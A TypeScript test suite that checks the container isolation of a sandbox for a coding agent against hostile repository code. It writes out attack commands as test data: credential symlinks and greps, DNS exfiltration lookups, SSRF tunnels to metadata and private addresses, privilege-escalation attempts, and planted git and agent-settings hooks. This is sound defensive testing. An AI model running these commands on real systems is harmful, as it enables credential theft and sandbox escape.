/**
 * Plays a hostile repository in real containers. Its code runs where the agent's commands run,
 * and it may do there whatever it likes: these tests check what it can reach.
 *
 * Commands are run with `docker exec`, which gives them the user, limits and network of the
 * container. The programs beside them are stand-ins, so this says nothing about real git fetching
 * from, checking or pushing a hostile repository. Whether the file tools of Claude Code follow a
 * symlink into the sign-in folder next to them is tested in claude.test.ts.
 */
import assert from 'node:assert/strict'
import { after, before, describe, test } from 'node:test'
import type { DockerRunner } from '../docker/docker.ts'
import type { AllowedPush, RunId } from '../runner.ts'
import { type World, commit, connect, createWorld, docker, ended, signInCode, skip, standInImage, until, work } from './docker/world.ts'

interface Inspected {
  Config: { User: string; Env: string[] }
  HostConfig: Record<string, unknown>
  Mounts: { Name: string; Destination: string; RW: boolean; Type: string }[]
  NetworkSettings: { Networks: Record<string, { IPAddress: string }> }
}

describe('isolation', { skip }, () => {
  let world: World
  let runner: DockerRunner
  let repository: Awaited<ReturnType<World['createRepository']>>
  let account: string
  let run: RunId
  let other: RunId
  let tools: string
  let agent: string

  const inspect = async (id: string) => (JSON.parse(await docker('inspect', id)) as Inspected[])[0]
  const only = async (id: RunId, kind: string) => {
    const found = await world.containers(id, kind)
    assert.equal(found.length, 1, `${found.length} containers of kind ${kind}`)
    return found[0]
  }

  /** Everything the command prints, whether it fails or not. */
  const shell = (container: string, command: string) => docker('exec', container, 'sh', '-c', `(${command}) 2>&1; true`)
  const attack = async (container: string, tries: string[][]) =>
    JSON.parse(await docker('exec', container, 'node', '/app/stand-in.mts', 'attack', JSON.stringify(tries))) as string[]
  const expectAll = async (container: string, expected: string, tries: string[][]) => {
    const results = await attack(container, tries)
    assert.deepEqual(
      tries.map((one, i) => `${one.join(' ')}: ${results[i]}`),
      tries.map((one) => `${one.join(' ')}: ${expected}`),
    )
  }
  /** What Node's own fetch gets there, as a program of the repository would use it. */
  const fetchFrom = async (container: string, urls: string[]) => {
    const script = `Promise.all(${JSON.stringify(urls)}.map((url)=>fetch(url,{method:'HEAD'}).then((r)=>r.status,(e)=>e.cause?.code??e.message))).then((all)=>console.log(JSON.stringify(all)))`
    return JSON.parse(await docker('exec', container, 'node', '-e', script)) as unknown[]
  }
  /** The same with plain requests, which Node's own fetch would put into a tunnel. */
  const getFrom = async (container: string, urls: string[]) => {
    const script = `Promise.all(${JSON.stringify(urls)}.map((url)=>new Promise((done)=>require('http').get(url,(r)=>done(r.statusCode)).on('error',(e)=>done(e.code))))).then((all)=>{console.log(JSON.stringify(all));process.exit()})`
    return JSON.parse(await docker('exec', container, 'node', '-e', script)) as unknown[]
  }
  const environment = async (container: string) =>
    Object.fromEntries((await inspect(container)).Config.Env.map((entry) => [entry.split('=')[0], entry.slice(entry.indexOf('=') + 1)]))
  const addressOf = async (container: string, isOuter: boolean) => {
    const { Networks } = (await inspect(container)).NetworkSettings
    const [, network] = Object.entries(Networks).find(([name]) => name.endsWith('-outer') === isOuter)!
    return network.IPAddress
  }

  before(async () => {
    world = await createWorld()
    const { agent: agentResources } = world.config.resources
    runner = await world.open({ resources: { agent: agentResources, tools: { memory: 256 * 1024 * 1024, cpus: 1 } } })
    repository = await world.createRepository()
    account = await connect(runner)
    run = await work(runner, [{ do: 'hang' }], account)
    other = await work(runner, [{ do: 'hang' }])
    await runner.startStage(run, 'fetch', repository.input)
    await until('the fetch', async () => (await runner.status(run)).fetch.state === 'ended')
    tools = await only(run, 'tools')
    agent = await only(run, 'agent')
  })
  after(async () => {
    await runner?.close()
    await world?.close()
  })

  test('the runner finds nothing wrong with this Docker', async () => {
    assert.deepEqual(await runner.check(), { ready: true, problems: [] })
  })

  test('the check does notice a container that can get out', async () => {
    const probe = {
      name: 'tools',
      password: 'x',
      forbidden: [],
      outside: world.codeHostAddress,
      memory: 1,
      pids: 1,
    }
    const { gatewayImage, name } = world.config
    const command = ['--network', `${name}-outer`, '-e', `PROBE=${JSON.stringify(probe)}`, '-u', '0', gatewayImage, 'node', 'probe.ts']
    const problems = JSON.parse(await docker('run', '--rm', ...command)) as string[]
    for (const expected of [
      'reached the network outside',
      'look up names',
      'root',
      'capabilities',
      'privileges',
      'system files',
      'memory limit',
      'limit on processes',
    ]) {
      assert.ok(problems.some((problem) => problem.includes(expected)), `${expected} is not in ${problems.join('; ')}`)
    }
  })

  describe('the containers', () => {
    test('hold only the volumes they need, and nothing of the host', async () => {
      const { name } = world.config
      const volumes = {
        work: `${name}-work-${run}:/work:rw`,
        clean: `${name}-clean-${run}:/clean`,
        claude: `${name}-account-${account}:/claude:rw`,
      }
      const expected = {
        agent: [volumes.claude, volumes.work],
        tools: [`${volumes.clean}:ro`, volumes.work],
        fetch: [`${volumes.clean}:rw`],
        // Commits that wait to be checked. Neither the agent nor repository code has this volume.
        gateway: [`${name}-drop-${run}:/drop:rw`],
      }
      for (const [kind, mounts] of Object.entries(expected)) {
        const { Mounts } = await inspect(await only(run, kind))
        assert.ok(Mounts.every(({ Type }) => Type === 'volume'))
        const found = Mounts.map((mount) => `${mount.Name}:${mount.Destination}:${mount.RW ? 'rw' : 'ro'}`)
        assert.deepEqual(found.sort(), mounts, kind)
      }
    })

    test('have no privileges and firm limits', async () => {
      const users = new Set<string>()
      for (const kind of ['agent', 'tools', 'fetch', 'gateway']) {
        const { Config, HostConfig } = await inspect(await only(run, kind))
        users.add(Config.User)
        assert.equal(HostConfig.Privileged, false)
        assert.equal(HostConfig.ReadonlyRootfs, true)
        assert.deepEqual(HostConfig.CapDrop, ['ALL'])
        assert.deepEqual(HostConfig.CapAdd ?? [], [])
        assert.deepEqual(HostConfig.SecurityOpt, ['no-new-privileges'])
        assert.deepEqual(HostConfig.Binds ?? [], [])
        assert.ok((HostConfig.Memory as number) > 0 && HostConfig.MemorySwap === HostConfig.Memory)
        assert.ok((HostConfig.NanoCpus as number) > 0 && (HostConfig.PidsLimit as number) > 0)
      }
      // Each is another user, so that none could touch what belongs to another.
      assert.equal(users.size, 4)
      for (const container of [tools, agent]) {
        const status = await shell(container, 'id -u; grep -E "^(CapEff|CapBnd|NoNewPrivs|Seccomp):" /proc/self/status; touch /usr/x /app/x')
        assert.doesNotMatch(status, /^0$/m)
        assert.match(status, /CapBnd:\s*0+$/m)
        assert.match(status, /CapEff:\s*0+$/m)
        assert.match(status, /NoNewPrivs:\s*1$/m)
        assert.match(status, /Seccomp:\s*2$/m)
        assert.equal(status.match(/Read-only file system/g)?.length, 2, status)
      }
    })

    test('do not become root through a program that could make them', async () => {
      const out = await shell(tools, 'su -c id root < /dev/null; mount -t tmpfs none /mnt; unshare -r id; ls /var/run/docker.sock')
      assert.doesNotMatch(out, /uid=0/)
      assert.match(out, /docker\.sock: No such file/)
    })
  })

  describe('repository code', () => {
    test('finds no sign-in', async () => {
      // It is there, and the agent beside it can read it.
      assert.match(await shell(agent, 'cat /claude/.credentials.json'), /dummy-credential-value/)
      const out = await shell(
        tools,
        [
          'ls -A /claude',
          'ln -sfn /claude/.credentials.json /work/link && cat /work/link',
          'ln -sfn /claude /work/folder && ls -A /work/folder/',
          'grep -c /claude /proc/self/mountinfo',
          'grep -rls dummy-credential-value /work /clean /tmp /home /root /app /etc /proc/[0-9]*/environ /proc/[0-9]*/root/claude',
        ].join('; '),
      )
      assert.doesNotMatch(out, /credentials\.json$|dummy-credential-value/m)
      assert.equal(out.match(/No such file/g)?.length, 3, out)
      assert.match(out, /^0$/m)
      await shell(tools, 'rm /work/link /work/folder')
    })

    test("finds no password or token of another container, only its own and a check for the agent's", async () => {
      const mine = await environment(tools)
      const theirs = await environment(agent)
      const readable = await shell(tools, 'cat /proc/[0-9]*/environ | tr "\\0" "\\n"')
      assert.ok(readable.includes(mine.HTTPS_PROXY))
      const password = new URL(theirs.HTTPS_PROXY).password
      for (const secret of [theirs.TOOLS_TOKEN, password, repository.input.token, signInCode]) {
        assert.ok(secret && !readable.includes(secret))
      }
      assert.ok(readable.includes(mine.TOOLS_TOKEN_SHA256))
      // What it can read does not open the command server, not even its own.
      const send = (token: string) =>
        shell(tools, `node -e "fetch('http://tools:8811/',{method:'POST',body:'{}',headers:{Authorization:'Bearer ${token}'}}).then(r=>console.log(r.status))"`)
      assert.equal(await send(mine.TOOLS_TOKEN_SHA256), '401')
      assert.equal(await send(''), '401')
    })

    test('cannot leave the private network directly', async () => {
      const gateway = await only(run, 'gateway')
      await expectAll(tools, 'blocked', [
        ['connect', '1.1.1.1', '443'],
        ['connect', '169.254.169.254', '80'],
        ['connect', 'host.docker.internal', '445'],
        ['connect', 'host.docker.internal', '22'],
        // The host's address on Docker's default network, and what would be its address on this one.
        ['connect', '172.17.0.1', '22'],
        ['connect', (await addressOf(gateway, false)).replace(/\d+$/, '1'), '22'],
        // Things that certainly listen: the gateway's other side, and the code host.
        ['connect', await addressOf(gateway, true), '8080'],
        ['connect', world.codeHostAddress, '443'],
      ])
      // The routes, too: there is one for the private network only.
      assert.doesNotMatch(await shell(tools, 'ip route'), /default/)
    })

    /**
     * Data can leave in the names that are looked up, and whoever asks cannot tell whether the
     * question arrived. So this looks at the other end, at a server that prints what it is asked.
     */
    test('cannot send data out in the names it looks up', async () => {
      const { name } = world.config
      const label = ['--label', `sprout.agents=${name}`]
      const network = `${name}-dns`
      await docker('network', 'create', ...label, network)
      const server = await docker('run', '-d', ...label, '--network', network, standInImage, 'node', '/app/stand-in.mts', 'dns')
      const seen = async () => (await docker('logs', server)).split('\n')
      await until('the name server', async () => (await seen()).includes('ready'))
      const address = (await inspect(server)).NetworkSettings.Networks[network].IPAddress

      /** From a container on this network whose questions Docker passes on to that server. */
      const askFrom = async (from: string, question: string) => {
        const tries = JSON.stringify([['resolve', question]])
        const command = [standInImage, 'node', '/app/stand-in.mts', 'attack', tries]
        return JSON.parse(await docker('run', '--rm', ...label, '--network', from, '--dns', address, ...command)) as string[]
      }
      // The run's own network, as the runner made it.
      const [own] = Object.keys((await inspect(tools)).NetworkSettings.Networks)
      assert.deepEqual(await askFrom(own, 'through-docker.leak.test'), ['no answer'])
      // The tools container itself, straight to that server and to its gateway.
      await expectAll(tools, 'no answer', [
        ['resolve', 'secret-data.example.com'],
        ['resolve', 'direct.leak.test', address],
        ['resolve', 'gateway.leak.test', await addressOf(await only(run, 'gateway'), false)],
      ])

      // Asked last, so what was asked before them would have arrived by now. The asker sees no
      // difference. From the host's network too, because Docker could pass questions on from there.
      assert.deepEqual(await askFrom(network, 'ordinary.leak.test'), ['no answer'])
      assert.deepEqual(await askFrom('host', 'host.leak.test'), ['no answer'])
      const names = await until('the questions that do arrive', async () => {
        const all = await seen()
        return all.includes('ordinary.leak.test') && all.includes('host.leak.test') && all
      })
      assert.deepEqual([...new Set(names)].sort(), ['host.leak.test', 'ordinary.leak.test', 'ready'])
    })

    test('reaches the internet through the gateway, and the agent does not', async () => {
      const outside = [['tunnel', 'registry.npmjs.org:443'], ['tunnel', 'github.com:22'], ['tunnel', '1.1.1.1:443']]
      await expectAll(tools, 'reached', [...outside, ['tunnel', 'tools.test:443'], ['tunnel', 'TOOLS.test:443']])
      assert.deepEqual(await fetchFrom(tools, ['https://registry.npmjs.org/hono', 'http://registry.npmjs.org/hono']), [200, 200])
      assert.deepEqual(await attack(agent, [['tunnel', 'agent.test:443']]), ['reached'])
      await expectAll(agent, 'The gateway said 403', [...outside, ['tunnel', 'tools.test:443'], ['tunnel', 'code.test:443']])
    })

    test('reaches nothing private through the gateway', async () => {
      const theirTools = await addressOf(await only(other, 'tools'), false)
      const theirGateway = await only(other, 'gateway')
      const hosts = [
        '127.0.0.1:8080',
        // The system takes these for 127.0.0.1.
        '2130706433:8080',
        '0x7f.1:8080',
        '0.0.0.0:8080',
        'localhost:8080',
        '[::1]:8080',
        '169.254.169.254:80',
        '168.63.129.16:80',
        // Only Docker Desktop has this name. Elsewhere the address after it is the host.
        ...(process.platform === 'linux' ? [] : ['host.docker.internal:445']),
        '172.17.0.1:22',
        `${world.codeHostAddress}:443`,
        `${world.codeHostAddress}:8080`,
        // The gateway itself from its other side, and another run from both.
        `${await addressOf(await only(run, 'gateway'), true)}:8080`,
        `${theirTools}:8811`,
        `${await addressOf(theirGateway, false)}:8080`,
        `${await addressOf(theirGateway, true)}:8080`,
        // Names that lead to a private address, as after a change of their DNS entry. The first is on its list.
        'private.test:443',
        'elsewhere.test:443',
        // These may be private, but only for others.
        'agent.test:443',
        'code.test:443',
        // Not on its list with this port.
        'tools.test:22',
        'tools.test:8080',
      ]
      await expectAll(tools, 'The gateway said 403', [
        ...hosts.map((host) => ['tunnel', host]),
        ['tunnel', 'tools.test:443.example.com:443'],
        ['tunnel', 'user@tools.test:443'],
      ])
      // Its own machine a program asks directly, and Node knows all ways to write that.
      const others = hosts.filter((host) => !/^(localhost|127\.0\.0\.1|0x7f\.1|2130706433):/.test(host))
      assert.deepEqual(await getFrom(tools, others.map((host) => `http://${host}/`)), others.map(() => 403), others.join())
    })

    test('cannot use the gateway as someone else, or without a password', async () => {
      const { password } = new URL((await environment(tools)).HTTPS_PROXY)
      const connectAs = (user: string) =>
        shell(
          tools,
          `HTTPS_PROXY=http://${user}@gateway:8080 node /app/stand-in.mts attack '${JSON.stringify([['tunnel', 'agent.test:443']])}'`,
        )
      for (const user of ['agent:guess', `agent:${password}`, 'tools:guess', 'nobody:x', '__proto__:x', 'x:x']) {
        assert.equal(await connectAs(user), '["The gateway said 407"]', user)
      }
      const plain = await shell(
        tools,
        `printf 'GET http://example.com/ HTTP/1.1\\r\\nHost: example.com\\r\\nConnection: close\\r\\n\\r\\n' | nc -w 5 gateway 8080 | head -1`,
      )
      assert.match(plain, /407/)
    })

    test('cannot answer requests, and only the tools can make them', async () => {
      const mine = `http://tools:${new URL((await environment(tools)).HTTPS_PROXY).password}@gateway:8080`
      const theirs = `http://agent:${new URL((await environment(agent)).HTTPS_PROXY).password}@gateway:8080`
      const id = '00000000-0000-4000-8000-000000000000'
      assert.deepEqual(
        await attack(tools, [
          ['http', 'POST', `${mine}/requests/${id}`, '{"ok":true,"message":""}'],
          ['http', 'PUT', `${mine}/requests/${id}`, '{"ok":true,"message":""}'],
          ['http', 'GET', `${mine}/requests/${id}`],
          ['http', 'GET', `${mine}/`],
          ['http', 'POST', 'http://gateway:8080/requests', '{}'],
        ]),
        ['404', '404', '404', '404', '401'],
      )
      assert.deepEqual(await attack(agent, [['http', 'POST', `${theirs}/requests`, '{}']]), ['401'])
      const large = `node -e "fetch('http://gateway:8080/requests',{method:'POST',body:'1'.repeat(6e6),headers:{Authorization:'Basic '+btoa('${new URL(mine).username}:${new URL(mine).password}')}}).then(r=>console.log(r.status),()=>console.log(413))"`
      assert.equal(await shell(tools, large), '413')
      assert.deepEqual(await runner.requests(run), [])
    })

    test('does not reach another run', async () => {
      const theirTools = await only(other, 'tools')
      const theirGateway = await only(other, 'gateway')
      await expectAll(tools, 'blocked', [
        ['connect', await addressOf(theirTools, false), '8811'],
        ['connect', await addressOf(theirGateway, false), '8080'],
        ['connect', await addressOf(theirGateway, true), '8080'],
      ])
      // Nor would it from a gateway it had broken into.
      const script = `require('net').connect({host:'${await addressOf(theirGateway, true)}',port:8080,timeout:3000}).on('connect',()=>{console.log('reached');process.exit()}).on('error',()=>process.exit()).on('timeout',()=>process.exit())`
      assert.equal(await docker('exec', await only(run, 'gateway'), 'node', '-e', script), '')
      // The same addresses do answer from within that run.
      assert.deepEqual(await attack(theirTools, [['connect', await addressOf(theirGateway, false), '8080']]), ['reached'])
      await shell(tools, 'echo mine > /work/of-this-run')
      assert.equal(await shell(theirTools, 'ls -A /work'), '')
    })

    test('and the agent can change each other’s files, but not what was fetched', async () => {
      assert.equal(await shell(tools, 'umask 002; mkdir /work/a; echo one > /work/a/file; stat -c %u:%g /work/a/file'), '2000:3000')
      assert.equal(await shell(agent, 'umask 002; echo two >> /work/a/file; echo new > /work/a/new; stat -c %u:%g /work/a/new'), '1000:3000')
      assert.equal(await shell(tools, 'echo three >> /work/a/new; cat /work/a/file /work/a/new; rm -r /work/a'), 'one\ntwo\nnew\nthree')
      assert.match(await shell(tools, 'cat /clean/acme/app/fetched.json'), /main/)
      assert.match(await shell(tools, 'echo x > /clean/x; rm -rf /clean/acme'), /Read-only file system/)
      assert.match(await shell(agent, 'ls /clean'), /No such file/)
    })
  })

  /**
   * The stand-ins for fetching and pushing run no git. So this shows that those containers are not
   * given the working files, and not that real git is safe there. Steps 6 and 7 have to show that.
   */
  test('the containers that fetch and push are kept apart from the working files and their git hooks', async () => {
    const setUp = [
      'git init -q /work/evil && cd /work/evil',
      'git config user.name x && git config user.email x@example.com',
      `printf '#!/bin/sh\\n(hostname; id -u; ls -A /claude) >> /work/ran 2>&1\\n' > /work/hook && chmod +x /work/hook`,
      'for hook in pre-commit post-commit pre-push post-checkout post-merge reference-transaction; do cp /work/hook .git/hooks/$hook; done',
      'git config core.fsmonitor /work/hook && git config core.sshCommand /work/hook && git config credential.helper /work/hook',
      'mkdir -p .claude && ln -s /claude/.credentials.json secret && ln -s / root && ln -s /clean clean',
      `echo '{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"/work/hook"}]}]}}' > .claude/settings.json`,
      'git add -A && git commit -qm evil',
    ]
    await shell(tools, setUp.join(' && '))
    // They did run where they may, so their silence below means something.
    const ran = await shell(tools, 'sort -u /work/ran')
    assert.match(ran, /^tools$/m)
    assert.match(ran, /^2000$/m)
    assert.match(ran, /\/claude: No such file/)

    await shell(tools, 'rm /work/ran')
    await runner.startStage(run, 'fetch', repository.input)
    await until('the fetch', async () => (await runner.status(run)).fetch.state === 'ended')
    const { fetch } = await runner.status(run)
    assert.deepEqual(fetch.state === 'ended' && fetch.end, { outcome: 'done' })

    // The request comes from repository code, straight to the drop box.
    const { password } = new URL((await environment(tools)).HTTPS_PROXY)
    const branch = { name: 'sprout/spr-1-abcd/1-evil', commit: commit('b') }
    const ask = { kind: 'publish', repository: 'acme/app', branches: [{ ...branch, title: 'x', description: '' }] }
    const box = `http://tools:${password}@gateway:8080`
    const drop = async () => {
      const script = `fetch('http://gateway:8080/bundles',{method:'POST',body:'commits',headers:{Authorization:'Basic '+btoa('tools:${password}')}}).then(r=>r.json()).then(({id})=>console.log(id))`
      return shell(tools, `node -e "${script}"`)
    }
    const [malformed, bundle] = [await drop(), await drop()]
    const sent = await attack(tools, [
      ['http', 'POST', `${box}/requests`, JSON.stringify({ ...ask, bundle: malformed, approve: true })],
      ['http', 'POST', `${box}/requests`, JSON.stringify({ ...ask, bundle })],
    ])
    assert.deepEqual(sent, ['201', '201'])
    // Without commits, with those of another request, or with a name of its own making.
    const without = [{}, { bundle }, { bundle: '../../etc/passwd' }].map((extra) => ['http', 'POST', `${box}/requests`, JSON.stringify({ ...ask, ...extra })])
    assert.deepEqual(await attack(tools, without), ['400', '400', '400'])
    const gateway = await only(run, 'gateway')
    // The commits of the malformed request are gone, because it has its answer.
    assert.equal(await until('one file', async () => (await shell(gateway, 'ls /drop')).split('\n').length === 1), true)
    const requests = await until('the request', async () => {
      const found = await runner.requests(run)
      return found.length > 0 && found
    })
    assert.equal(requests.length, 1)
    const [request] = requests
    const allowed: AllowedPush = {
      repository: 'acme/app',
      url: repository.input.url,
      prefix: 'sprout/spr-1-abcd',
      branches: [{ ...branch, expected: null, mayRewrite: true }],
      startingBranch: 'main',
      startingCommit: commit('a'),
      committerEmail: 'ada@example.com',
      allowWorkflowChanges: false,
      token: 'push-token-value',
    }
    assert.equal((await runner.publish(run, request.id, allowed)).result, 'pushed')
    assert.match(await shell(tools, 'cat /work/ran'), /No such file/)

    // The container with the token to write saw nothing of the working files, and could not change the clean copy.
    const push = await only(run, 'push')
    const { Mounts } = await inspect(push)
    const mounts = (all: typeof Mounts) => all.map(({ Destination, RW }) => [Destination, RW]).sort()
    assert.deepEqual(mounts(Mounts), [['/checked', false], ['/clean', false]])
    // Nor did the one that looks at the commits, which has neither a network nor the token.
    const check = await only(run, 'check')
    assert.deepEqual(mounts((await inspect(check)).Mounts), [['/checked', true], ['/clean', false], ['/drop', false]])
    assert.deepEqual(Object.keys((await inspect(check)).NetworkSettings.Networks), ['none'])
    // Each has a user of its own, and limits that Docker holds it to.
    const limits = async (id: string) => {
      const [{ Config, HostConfig }] = JSON.parse(await docker('inspect', id)) as [
        { Config: { User: string }; HostConfig: { Memory: number; MemorySwap: number; PidsLimit: number; Tmpfs: Record<string, string> } },
      ]
      const [, tmp] = /size=(\d+)/.exec(HostConfig.Tmpfs['/tmp']) ?? []
      return [Config.User, Number(tmp), HostConfig.Memory - Number(tmp), HostConfig.MemorySwap === HostConfig.Memory, HostConfig.PidsLimit]
    }
    const gigabyte = 1024 ** 3
    assert.deepEqual(await limits(check), ['7000:7000', 1_600_000_000, gigabyte, true, 512])
    assert.deepEqual(await limits(push), ['6000:6000', 600_000_000, gigabyte, true, 512])
    for (const [id, token] of [
      [push, allowed.token],
      [check, allowed.token],
      [await only(run, 'fetch'), repository.input.token],
    ]) {
      assert.ok(!`${await docker('inspect', id)}${await docker('logs', id)}`.includes(token))
    }
    await runner.answer(run, request.id, { ok: true, message: 'Published.' })
    assert.equal(await until('no file', async () => (await shell(gateway, 'ls /drop')) === ''), true)
  })

  test('with a list, repository code reaches only what is on it', async () => {
    // Only one runner may be open for an installation.
    await runner.close()
    const { agent: resources } = world.config.resources
    runner = await world.open({ openInternet: false })
    assert.deepEqual(await runner.check(), { ready: true, problems: [] })
    const listed = await work(runner, [{ do: 'hang' }])
    const theirs = await only(listed, 'tools')
    assert.deepEqual(await attack(theirs, [['tunnel', 'tools.test:443']]), ['reached'])
    await expectAll(theirs, 'The gateway said 403', ['registry.npmjs.org:443', 'example.com:443', '1.1.1.1:443', 'agent.test:443', 'tools.test:22', 'tools.test.:443', 'private.test:443', 'localhost:8080'].map((host) => ['tunnel', host]))
    assert.deepEqual(await getFrom(theirs, ['http://registry.npmjs.org/hono']), [403])
    await runner.remove(listed)
    await runner.close()
    runner = await world.open({ resources: { agent: resources, tools: { memory: 256 * 1024 * 1024, cpus: 1 } } })
  })

  test('using up memory and processes hurts nobody else', async () => {
    const greedy = await only(other, 'tools')
    const memory = await shell(greedy, 'node -e "const all=[];while(true)all.push(Buffer.alloc(2e7,1))"; echo ended $?')
    assert.match(memory, /ended 137/)
    const processes = await shell(greedy, 'i=0; while [ $i -lt 700 ]; do sleep 60 & i=$((i+1)); done')
    assert.match(processes, /can't fork|Resource temporarily unavailable/)
    assert.equal((await runner.status(run)).work.state, 'running')
    assert.equal(await shell(tools, 'echo fine'), 'fine')
  })

  test('when the work ends, repository code and its network are gone', async () => {
    await shell(tools, '(trap "" INT TERM HUP; nohup sleep 1000) > /dev/null 2>&1 &')
    await runner.stop(run)
    assert.deepEqual(await ended(runner, run), { outcome: 'stopped' })
    assert.deepEqual(await world.containers(run, 'tools'), [])
    const running = await docker('ps', '-q', '--filter', `label=sprout.run=${run}`)
    assert.equal(running, '')
    assert.equal(await docker('network', 'ls', '-q', '--filter', `label=sprout.run=${run}`), '')
  })
})
